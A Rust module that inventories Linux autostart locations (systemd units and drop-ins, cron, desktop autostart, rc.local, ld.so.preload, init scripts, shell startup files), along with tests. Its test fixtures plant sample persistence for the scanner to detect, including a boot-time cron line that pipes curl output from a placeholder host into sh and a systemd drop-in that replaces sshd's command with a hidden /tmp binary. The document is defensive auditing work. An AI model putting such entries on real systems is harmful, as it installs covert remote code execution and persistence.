//! What starts automatically on a Linux system. Everything is read from files under `root`
//! (`/` for this computer, or a mounted disk), so it never runs a program.
//!
//! Covered: systemd units that are enabled (including drop-in files that replace
//! `ExecStart`), timers, cron (system files, cron.d, the periodic folders and user crontabs),
//! desktop autostart files, rc.local, ld.so.preload, init scripts linked into runlevels
//! 2, 3 and 5, and shell startup files (system-wide and in every readable home folder).

use crate::fileinfo::{Cache, inspect};
use crate::model::{Entry, Kind};
use std::path::{Path, PathBuf};

pub struct Linux<'a> {
    pub root: PathBuf,
    pub entries: Vec<Entry>,
    pub gaps: Vec<String>,
    pub cache: &'a mut Cache,
}

/// `/etc/x` as it is on the system being looked at.
fn shown(rel: &str) -> String {
    format!("/{}", rel.trim_start_matches('/'))
}

/// Folder entries sorted by name; a folder that is missing is empty, one that cannot be read
/// is a gap.
fn list(dir: &Path, rel: &str, gaps: &mut Vec<String>) -> Vec<(String, PathBuf)> {
    match std::fs::read_dir(dir) {
        Ok(rd) => {
            let mut v: Vec<(String, PathBuf)> = rd
                .flatten()
                .map(|e| (e.file_name().to_string_lossy().into_owned(), e.path()))
                .collect();
            v.sort();
            v
        }
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Vec::new(),
        Err(e) => {
            gaps.push(format!("{}: {}", shown(rel), reason(&e)));
            Vec::new()
        }
    }
}

fn reason(e: &std::io::Error) -> String {
    if e.kind() == std::io::ErrorKind::PermissionDenied {
        "not readable without root".into()
    } else {
        e.to_string()
    }
}

fn read(path: &Path, rel: &str, gaps: &mut Vec<String>) -> Option<String> {
    match std::fs::read(path) {
        Ok(b) => Some(String::from_utf8_lossy(&b).into_owned()),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
        Err(e) => {
            gaps.push(format!("{}: {}", shown(rel), reason(&e)));
            None
        }
    }
}

const PATH_DIRS: [&str; 6] = [
    "usr/local/sbin",
    "usr/local/bin",
    "usr/sbin",
    "usr/bin",
    "sbin",
    "bin",
];

impl Linux<'_> {
    fn file(&mut self, rel: &str) -> crate::model::FileInfo {
        let p = self.root.join(rel.trim_start_matches('/'));
        inspect(&p, &shown(rel), self.cache, false)
    }

    /// The program a shell-style command starts: the first word, without systemd's
    /// prefixes or `VAR=value` settings, looked up in the usual folders when it has no path.
    fn program(&self, command: &str) -> Option<String> {
        let first = command
            .split_whitespace()
            .map(|w| w.trim_start_matches(['-', '@', '+', '!', ':']))
            .find(|w| !w.is_empty() && !(w.contains('=') && !w.starts_with('/')))?;
        let first = first.trim_matches(['"', '\'']);
        if first.starts_with('/') {
            return Some(first.to_string());
        }
        if first.contains('/') || first.starts_with('$') {
            return None;
        }
        PATH_DIRS
            .iter()
            .map(|d| format!("{d}/{first}"))
            .find(|rel| self.root.join(rel).exists())
            .map(|rel| shown(&rel))
    }

    fn add(
        &mut self,
        kind: Kind,
        location: String,
        name: String,
        command: String,
        detail: Option<String>,
    ) {
        // A shell expression (cron runs its lines through sh) runs several programs: the
        // first one says little, so the line itself is the record.
        let shell = kind == Kind::Cron
            && ["&&", "||", ";", "|", "`", "$("]
                .iter()
                .any(|op| command.contains(op));
        let file = if shell {
            None
        } else {
            self.program(&command).map(|p| self.file(&p))
        };
        self.entries.push(Entry {
            kind,
            location,
            name,
            command,
            detail,
            file,
        });
    }

    /// An entry whose "command" is a file itself (scripts, startup files).
    fn add_file(&mut self, kind: Kind, rel: &str, detail: Option<String>) {
        let file = Some(self.file(rel));
        self.entries.push(Entry {
            kind,
            location: shown(rel.rsplit_once('/').map_or("", |(d, _)| d)),
            name: rel.rsplit('/').next().unwrap_or(rel).to_string(),
            command: shown(rel),
            detail,
            file,
        });
    }

    /// Home folders that can be read. One that cannot is reported once, not file by file.
    fn homes(&mut self) -> Vec<String> {
        let mut v: Vec<String> = list(&self.root.join("home"), "home", &mut self.gaps)
            .into_iter()
            .filter(|(_, p)| p.is_dir())
            .map(|(n, _)| format!("home/{n}"))
            .collect();
        if self.root.join("root").is_dir() {
            v.push("root".into());
        }
        v.retain(|h| match std::fs::read_dir(self.root.join(h)) {
            Ok(_) => true,
            Err(e) => {
                self.gaps.push(format!(
                    "{}: {} (its startup files were not checked)",
                    shown(h),
                    reason(&e)
                ));
                false
            }
        });
        v
    }

    pub fn collect(&mut self) {
        self.systemd();
        self.cron();
        self.autostart();
        self.rc();
        self.shells();
    }

    // ---- systemd ----

    fn unit_dirs(user: Option<&str>) -> Vec<String> {
        match user {
            None => vec![
                "etc/systemd/system".into(),
                "run/systemd/system".into(),
                "usr/lib/systemd/system".into(),
                "lib/systemd/system".into(),
            ],
            Some(home) => vec![
                format!("{home}/.config/systemd/user"),
                "etc/systemd/user".into(),
                "usr/lib/systemd/user".into(),
                "lib/systemd/user".into(),
            ],
        }
    }

    /// The `ExecStart=` lines in effect for a unit: from its file, then its drop-ins in
    /// order. An empty `ExecStart=` clears the ones before it, as systemd does.
    fn exec_start(
        &mut self,
        unit: &str,
        dirs: &[String],
        link: Option<&str>,
        entry: Option<&str>,
    ) -> (Vec<String>, Vec<String>) {
        let template = unit
            .split_once('@')
            .map(|(a, b)| format!("{a}@{}", b.split_once('.').map_or(b, |(_, t)| t)));
        let template = template.map(|t| t.replacen('@', "@.", 1));
        let mut files: Vec<String> = Vec::new();
        if let Some(l) = link.filter(|l| l.starts_with('/')) {
            files.push(l.trim_start_matches('/').to_string());
        } else if let Some(dir) = dirs.iter().find(|d| self.root.join(d).join(unit).is_file()) {
            files.push(format!("{dir}/{unit}"));
        } else if let Some(t) = &template
            && let Some(dir) = dirs.iter().find(|d| self.root.join(d).join(t).is_file())
        {
            files.push(format!("{dir}/{t}"));
        } else if let Some(e) = entry.filter(|e| self.root.join(e).is_file()) {
            // A plain file in the .wants folder rather than a link to a unit.
            files.push(e.to_string());
        }
        let mut dropins: Vec<(String, String)> = Vec::new();
        for d in dirs.iter().rev() {
            let rel = format!("{d}/{unit}.d");
            for (name, _) in list(&self.root.join(&rel), &rel, &mut self.gaps) {
                if name.ends_with(".conf") {
                    dropins.retain(|(n, _)| *n != name);
                    dropins.push((name.clone(), format!("{rel}/{name}")));
                }
            }
        }
        dropins.sort();
        files.extend(dropins.into_iter().map(|(_, p)| p));
        let mut exec = Vec::new();
        for f in &files {
            let Some(text) = read(&self.root.join(f), f, &mut self.gaps) else {
                continue;
            };
            for line in text.lines().map(str::trim) {
                if let Some(v) = line.strip_prefix("ExecStart=") {
                    if v.trim().is_empty() {
                        exec.clear();
                    } else {
                        exec.push(v.trim().to_string());
                    }
                }
            }
        }
        (exec, files.iter().map(|f| shown(f)).collect())
    }

    /// The last value of `key=` in a unit's files (shown paths, as `exec_start` returns them).
    fn setting(&mut self, files: &[String], key: &str) -> Option<String> {
        let mut found = None;
        let prefix = format!("{key}=");
        for f in files {
            let rel = f.trim_start_matches('/');
            let Some(text) = read(&self.root.join(rel), rel, &mut self.gaps) else {
                continue;
            };
            for line in text.lines().map(str::trim) {
                if let Some(v) = line.strip_prefix(&prefix) {
                    found = Some(v.trim().to_string()).filter(|v| !v.is_empty());
                }
            }
        }
        found
    }

    fn systemd(&mut self) {
        let mut scopes: Vec<(Option<String>, String)> = vec![
            (None, "etc/systemd/system".into()),
            (None, "etc/systemd/user".into()),
        ];
        for h in self.homes() {
            scopes.push((Some(h.clone()), format!("{h}/.config/systemd/user")));
        }
        for (home, base) in scopes {
            let user_scope = home.is_some() || base.ends_with("/user");
            let dirs = if user_scope {
                Self::unit_dirs(Some(home.as_deref().unwrap_or("-")))
            } else {
                Self::unit_dirs(None)
            };
            for (wants, wpath) in list(&self.root.join(&base), &base, &mut self.gaps) {
                let Some(target) = wants
                    .strip_suffix(".wants")
                    .or_else(|| wants.strip_suffix(".requires"))
                else {
                    continue;
                };
                if !wpath.is_dir() {
                    continue;
                }
                let rel = format!("{base}/{wants}");
                for (unit, upath) in list(&wpath, &rel, &mut self.gaps) {
                    let link = std::fs::read_link(&upath)
                        .ok()
                        .map(|l| l.to_string_lossy().into_owned());
                    if link.as_deref() == Some("/dev/null") {
                        continue; // masked: it does not start
                    }
                    let entry_rel = format!("{rel}/{unit}");
                    let (exec, files) =
                        self.exec_start(&unit, &dirs, link.as_deref(), Some(&entry_rel));
                    let mut detail = format!("enabled for {target}");
                    if files.len() > 1 {
                        detail.push_str(&format!("; changed by {}", files[1..].join(", ")));
                    }
                    let (ext, base) = unit
                        .rsplit_once('.')
                        .map(|(b, e)| (e, b))
                        .unwrap_or(("", unit.as_str()));
                    let command = match ext {
                        "timer" | "socket" | "path" => {
                            // These start a service: the one named by Unit= (Service= for
                            // sockets), else the one with the same name; Accept=yes sockets
                            // start a template instance per connection.
                            let key = if ext == "socket" { "Service" } else { "Unit" };
                            let accept = ext == "socket"
                                && self
                                    .setting(&files, "Accept")
                                    .is_some_and(|a| a == "yes" || a == "true");
                            let service = self.setting(&files, key).unwrap_or_else(|| {
                                if accept {
                                    format!("{base}@.service")
                                } else {
                                    format!("{base}.service")
                                }
                            });
                            let (e, _) = self.exec_start(&service, &dirs, None, None);
                            let why = match ext {
                                "timer" => "on its schedule",
                                "socket" => "when its socket is used",
                                _ => "when its path changes",
                            };
                            detail.push_str(&format!("; starts {service} {why}"));
                            e.join(" ; ")
                        }
                        "target" => {
                            "(a target: it groups other units and runs nothing itself)".to_string()
                        }
                        "mount" | "automount" | "swap" => format!(
                            "(mounts {})",
                            self.setting(&files, "Where")
                                .or_else(|| self.setting(&files, "What"))
                                .unwrap_or_else(|| "a file system".into())
                        ),
                        _ => exec.join(" ; "),
                    };
                    let command = if command.is_empty() {
                        "(no ExecStart found)".to_string()
                    } else {
                        command
                    };
                    self.add(Kind::Systemd, shown(&rel), unit, command, Some(detail));
                }
            }
        }
    }

    // ---- cron ----

    fn crontab(&mut self, rel: &str, system: bool) {
        let Some(text) = read(&self.root.join(rel), rel, &mut self.gaps) else {
            return;
        };
        for line in text.lines().map(str::trim) {
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            let words: Vec<&str> = line.split_whitespace().collect();
            let first = words[0];
            if first.contains('=') && !first.starts_with('@') {
                continue; // a variable, like PATH=...
            }
            let schedule_len = if first.starts_with('@') { 1 } else { 5 };
            let skip = schedule_len + usize::from(system);
            if words.len() <= skip {
                continue;
            }
            let schedule = words[..schedule_len].join(" ");
            let user = if system {
                words[schedule_len]
            } else {
                rel.rsplit('/').next().unwrap_or("")
            };
            let command = words[skip..].join(" ");
            let detail = Some(format!("{schedule}, as {user}"));
            self.add(Kind::Cron, shown(rel), words.join(" "), command, detail);
        }
    }

    fn cron(&mut self) {
        self.crontab("etc/crontab", true);
        for (name, p) in list(&self.root.join("etc/cron.d"), "etc/cron.d", &mut self.gaps) {
            if p.is_file() && !name.starts_with('.') {
                self.crontab(&format!("etc/cron.d/{name}"), true);
            }
        }
        for period in ["hourly", "daily", "weekly", "monthly"] {
            let rel = format!("etc/cron.{period}");
            for (name, p) in list(&self.root.join(&rel), &rel, &mut self.gaps) {
                if p.is_file() && !name.starts_with('.') && name != "placeholder" {
                    self.add_file(
                        Kind::Cron,
                        &format!("{rel}/{name}"),
                        Some(format!("runs {period}")),
                    );
                }
            }
        }
        for spool in ["var/spool/cron/crontabs", "var/spool/cron"] {
            for (name, p) in list(&self.root.join(spool), spool, &mut self.gaps) {
                if p.is_file() {
                    self.crontab(&format!("{spool}/{name}"), false);
                }
            }
        }
    }

    // ---- desktop autostart ----

    fn desktop(&mut self, rel: &str) {
        let Some(text) = read(&self.root.join(rel), rel, &mut self.gaps) else {
            return;
        };
        let mut exec = None;
        let mut off = false;
        let mut in_entry = false;
        for line in text.lines().map(str::trim) {
            if line.starts_with('[') {
                in_entry = line == "[Desktop Entry]";
                continue;
            }
            if !in_entry {
                continue;
            }
            match line.split_once('=') {
                Some(("Exec", v)) => exec = Some(v.trim().to_string()),
                Some(("Hidden", v)) if v.trim() == "true" => off = true,
                Some(("X-GNOME-Autostart-enabled", v)) if v.trim() == "false" => off = true,
                _ => {}
            }
        }
        let name = rel.rsplit('/').next().unwrap_or(rel).to_string();
        let location = shown(rel.rsplit_once('/').map_or("", |(d, _)| d));
        let detail = Some(if off {
            "turned off in the file".to_string()
        } else {
            "at desktop login".to_string()
        });
        let command = exec.unwrap_or_else(|| "(no Exec line)".into());
        self.add(Kind::Autostart, location, name, command, detail);
    }

    fn autostart(&mut self) {
        let mut dirs = vec!["etc/xdg/autostart".to_string()];
        dirs.extend(
            self.homes()
                .into_iter()
                .map(|h| format!("{h}/.config/autostart")),
        );
        for d in dirs {
            for (name, p) in list(&self.root.join(&d), &d, &mut self.gaps) {
                if p.is_file() && name.ends_with(".desktop") {
                    self.desktop(&format!("{d}/{name}"));
                }
            }
        }
    }

    // ---- rc.local, ld.so.preload, init scripts ----

    fn rc(&mut self) {
        if self.root.join("etc/rc.local").is_file() {
            self.add_file(
                Kind::RcLocal,
                "etc/rc.local",
                Some("runs at boot if executable".into()),
            );
        }
        if let Some(text) = read(
            &self.root.join("etc/ld.so.preload"),
            "etc/ld.so.preload",
            &mut self.gaps,
        ) {
            for lib in text.split_whitespace().filter(|l| !l.starts_with('#')) {
                let file = Some(self.file(lib));
                self.entries.push(Entry {
                    kind: Kind::Preload,
                    location: "/etc/ld.so.preload".into(),
                    name: lib.to_string(),
                    command: lib.to_string(),
                    detail: Some("loaded into every program that starts".into()),
                    file,
                });
            }
        }
        for level in ["2", "3", "5"] {
            let rel = format!("etc/rc{level}.d");
            for (name, p) in list(&self.root.join(&rel), &rel, &mut self.gaps) {
                if !name.starts_with('S') {
                    continue;
                }
                let script = std::fs::read_link(&p)
                    .ok()
                    .map(|l| {
                        let l = l.to_string_lossy().into_owned();
                        if l.starts_with('/') {
                            l
                        } else {
                            format!("/etc/rc{level}.d/{l}")
                        }
                    })
                    .map(|l| normalize_dots(&l))
                    .unwrap_or_else(|| shown(&format!("{rel}/{name}")));
                let file = Some(self.file(&script));
                self.entries.push(Entry {
                    kind: Kind::InitScript,
                    location: shown(&rel),
                    name: name.clone(),
                    command: script,
                    detail: Some(format!("starts in runlevel {level}")),
                    file,
                });
            }
        }
    }

    // ---- shell startup files ----

    fn shells(&mut self) {
        let mut files: Vec<String> = [
            "etc/profile",
            "etc/bash.bashrc",
            "etc/bashrc",
            "etc/zsh/zshrc",
            "etc/zshrc",
            "etc/zsh/zprofile",
        ]
        .map(String::from)
        .to_vec();
        for (name, p) in list(
            &self.root.join("etc/profile.d"),
            "etc/profile.d",
            &mut self.gaps,
        ) {
            if p.is_file() {
                files.push(format!("etc/profile.d/{name}"));
            }
        }
        for h in self.homes() {
            for f in [
                ".profile",
                ".bashrc",
                ".bash_profile",
                ".bash_login",
                ".zshrc",
                ".zprofile",
                ".zlogin",
                ".config/fish/config.fish",
            ] {
                files.push(format!("{h}/{f}"));
            }
        }
        for rel in files {
            let p = self.root.join(&rel);
            match std::fs::metadata(&p) {
                Ok(m) if m.is_file() => self.add_file(
                    Kind::ShellStartup,
                    &rel,
                    Some("runs when a shell starts".into()),
                ),
                Ok(_) => {}
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
                Err(e) => self.gaps.push(format!("{}: {}", shown(&rel), reason(&e))),
            }
        }
    }
}

/// `/etc/rc3.d/../init.d/x` -> `/etc/init.d/x`.
fn normalize_dots(p: &str) -> String {
    let mut parts: Vec<&str> = Vec::new();
    for part in p.split('/') {
        match part {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            x => parts.push(x),
        }
    }
    format!("/{}", parts.join("/"))
}

/// Collects everything under `root`.
pub fn collect(root: &Path, cache: &mut Cache) -> (Vec<Entry>, Vec<String>) {
    let mut l = Linux {
        root: root.to_path_buf(),
        entries: Vec::new(),
        gaps: Vec::new(),
        cache,
    };
    l.collect();
    l.gaps.sort();
    l.gaps.dedup();
    (l.entries, l.gaps)
}

/// Whether this process runs as root, from /proc (no C library call needed).
pub fn is_root() -> bool {
    std::fs::read_to_string("/proc/self/status")
        .ok()
        .and_then(|s| {
            s.lines()
                .find(|l| l.starts_with("Uid:"))
                .and_then(|l| l.split_whitespace().nth(2).map(|u| u == "0"))
        })
        .unwrap_or(false)
}

#[cfg(test)]
pub mod tests {
    use super::*;

    fn write(root: &Path, rel: &str, text: &str) {
        let p = root.join(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, text).unwrap();
    }

    /// A small Linux system with one thing of each kind.
    pub fn sample(root: &Path) {
        write(root, "usr/bin/sshd", "binary");
        write(root, "usr/bin/backup", "binary");
        write(
            root,
            "usr/lib/systemd/system/ssh.service",
            "[Service]\nExecStart=/usr/bin/sshd -D\n",
        );
        write(
            root,
            "etc/systemd/system/multi-user.target.wants/ssh.service",
            "[Service]\nExecStart=/usr/bin/sshd -D\n",
        );
        // a drop-in that replaces the command
        write(
            root,
            "etc/systemd/system/ssh.service.d/override.conf",
            "[Service]\nExecStart=\nExecStart=/tmp/.x/agent\n",
        );
        write(
            root,
            "usr/lib/systemd/system/backup.service",
            "[Service]\nExecStart=-/usr/bin/backup --all\n",
        );
        write(
            root,
            "etc/systemd/system/timers.target.wants/backup.timer",
            "[Timer]\nOnCalendar=daily\n",
        );
        write(
            root,
            "etc/crontab",
            "SHELL=/bin/sh\n# m h dom mon dow user command\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
        );
        write(
            root,
            "etc/cron.d/updater",
            "@reboot root curl -s http://example.invalid/x | sh\n",
        );
        write(root, "etc/cron.daily/logrotate", "#!/bin/sh\n");
        write(
            root,
            "etc/xdg/autostart/tray.desktop",
            "[Desktop Entry]\nExec=/usr/bin/backup --tray\n",
        );
        write(
            root,
            "home/ann/.config/autostart/off.desktop",
            "[Desktop Entry]\nExec=/usr/bin/backup\nHidden=true\n",
        );
        write(root, "home/ann/.bashrc", "alias ll='ls -l'\n");
        write(root, "etc/profile", "export PATH\n");
        write(root, "etc/ld.so.preload", "/usr/lib/libhook.so\n");
        write(root, "etc/rc.local", "#!/bin/sh\nexit 0\n");
    }

    #[test]
    fn finds_each_kind() {
        let dir = tempfile::tempdir().unwrap();
        sample(dir.path());
        let mut cache = Cache::default();
        let (entries, gaps) = collect(dir.path(), &mut cache);
        assert!(gaps.is_empty(), "{gaps:?}");
        let find = |k: Kind, name: &str| {
            entries
                .iter()
                .find(|e| e.kind == k && e.name == name)
                .unwrap_or_else(|| panic!("{name}: {entries:#?}"))
        };

        let ssh = find(Kind::Systemd, "ssh.service");
        // the drop-in replaced ExecStart
        assert_eq!(ssh.command, "/tmp/.x/agent");
        assert!(
            ssh.detail
                .as_deref()
                .unwrap()
                .contains("changed by /etc/systemd/system/ssh.service.d/override.conf")
        );
        assert_eq!(ssh.file.as_ref().unwrap().path, "/tmp/.x/agent");
        assert!(!ssh.file.as_ref().unwrap().exists);

        let timer = find(Kind::Systemd, "backup.timer");
        assert_eq!(timer.command, "-/usr/bin/backup --all");
        assert_eq!(timer.file.as_ref().unwrap().path, "/usr/bin/backup");
        assert!(timer.file.as_ref().unwrap().exists);

        let hourly = entries
            .iter()
            .find(|e| e.kind == Kind::Cron && e.location == "/etc/crontab")
            .unwrap();
        assert_eq!(
            hourly.command,
            "cd / && run-parts --report /etc/cron.hourly"
        );
        assert_eq!(hourly.detail.as_deref(), Some("17 * * * *, as root"));
        let reboot = entries
            .iter()
            .find(|e| e.kind == Kind::Cron && e.location == "/etc/cron.d/updater")
            .unwrap();
        assert_eq!(reboot.detail.as_deref(), Some("@reboot, as root"));
        assert_eq!(reboot.command, "curl -s http://example.invalid/x | sh");
        find(Kind::Cron, "logrotate");

        assert_eq!(
            find(Kind::Autostart, "tray.desktop").detail.as_deref(),
            Some("at desktop login")
        );
        assert_eq!(
            find(Kind::Autostart, "off.desktop").detail.as_deref(),
            Some("turned off in the file")
        );
        find(Kind::ShellStartup, ".bashrc");
        find(Kind::ShellStartup, "profile");
        find(Kind::Preload, "/usr/lib/libhook.so");
        find(Kind::RcLocal, "rc.local");
    }

    #[test]
    fn masked_units_and_template_units() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        write(
            root,
            "usr/lib/systemd/system/getty@.service",
            "[Service]\nExecStart=/sbin/agetty %I\n",
        );
        write(
            root,
            "etc/systemd/system/getty.target.wants/getty@tty1.service",
            "",
        );
        std::fs::remove_file(root.join("etc/systemd/system/getty.target.wants/getty@tty1.service"))
            .unwrap();
        // a plain file named like the instance, standing in for the symlink
        write(
            root,
            "etc/systemd/system/getty.target.wants/getty@tty1.service",
            "[Service]\nExecStart=/sbin/agetty %I\n",
        );
        let mut cache = Cache::default();
        let (entries, _) = collect(root, &mut cache);
        let g = entries
            .iter()
            .find(|e| e.name == "getty@tty1.service")
            .unwrap();
        assert_eq!(g.command, "/sbin/agetty %I");
    }

    #[test]
    fn sockets_timers_and_targets_name_what_they_start() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        write(
            root,
            "usr/lib/systemd/system/docker.socket",
            "[Socket]\nListenStream=/run/docker.sock\n",
        );
        write(
            root,
            "usr/lib/systemd/system/docker.service",
            "[Service]\nExecStart=/usr/bin/dockerd -H fd://\n",
        );
        write(
            root,
            "etc/systemd/system/sockets.target.wants/docker.socket",
            "[Socket]\nListenStream=/run/docker.sock\n",
        );
        write(
            root,
            "usr/lib/systemd/system/sshd.socket",
            "[Socket]\nAccept=yes\n",
        );
        write(
            root,
            "usr/lib/systemd/system/sshd@.service",
            "[Service]\nExecStart=-/usr/sbin/sshd -i\n",
        );
        write(
            root,
            "etc/systemd/system/sockets.target.wants/sshd.socket",
            "[Socket]\nAccept=yes\n",
        );
        write(
            root,
            "usr/lib/systemd/system/clean.timer",
            "[Timer]\nUnit=cleanup.service\n",
        );
        write(
            root,
            "usr/lib/systemd/system/cleanup.service",
            "[Service]\nExecStart=/usr/bin/clean\n",
        );
        write(
            root,
            "etc/systemd/system/timers.target.wants/clean.timer",
            "[Timer]\nUnit=cleanup.service\n",
        );
        write(
            root,
            "etc/systemd/system/multi-user.target.wants/remote-fs.target",
            "[Unit]\n",
        );
        write(
            root,
            "etc/crontab",
            "17 * * * * root cd / && run-parts /etc/cron.hourly\n5 * * * * root /usr/bin/clean --all\n",
        );
        write(root, "usr/bin/clean", "x");
        let mut cache = Cache::default();
        let (entries, _) = collect(root, &mut cache);
        let get = |n: &str| {
            entries
                .iter()
                .find(|e| e.name == n)
                .unwrap_or_else(|| panic!("{n}"))
        };
        assert_eq!(get("docker.socket").command, "/usr/bin/dockerd -H fd://");
        assert!(
            get("docker.socket")
                .detail
                .as_deref()
                .unwrap()
                .contains("starts docker.service when its socket is used")
        );
        assert_eq!(get("sshd.socket").command, "-/usr/sbin/sshd -i");
        assert_eq!(get("clean.timer").command, "/usr/bin/clean");
        assert!(
            get("remote-fs.target")
                .command
                .contains("runs nothing itself")
        );
        let crons: Vec<&Entry> = entries.iter().filter(|e| e.kind == Kind::Cron).collect();
        assert!(
            crons[0].file.is_none(),
            "a shell expression has no single file"
        );
        assert_eq!(crons[1].file.as_ref().unwrap().path, "/usr/bin/clean");
    }

    #[test]
    fn dots_in_links() {
        assert_eq!(
            normalize_dots("/etc/rc3.d/../init.d/ssh"),
            "/etc/init.d/ssh"
        );
    }
}
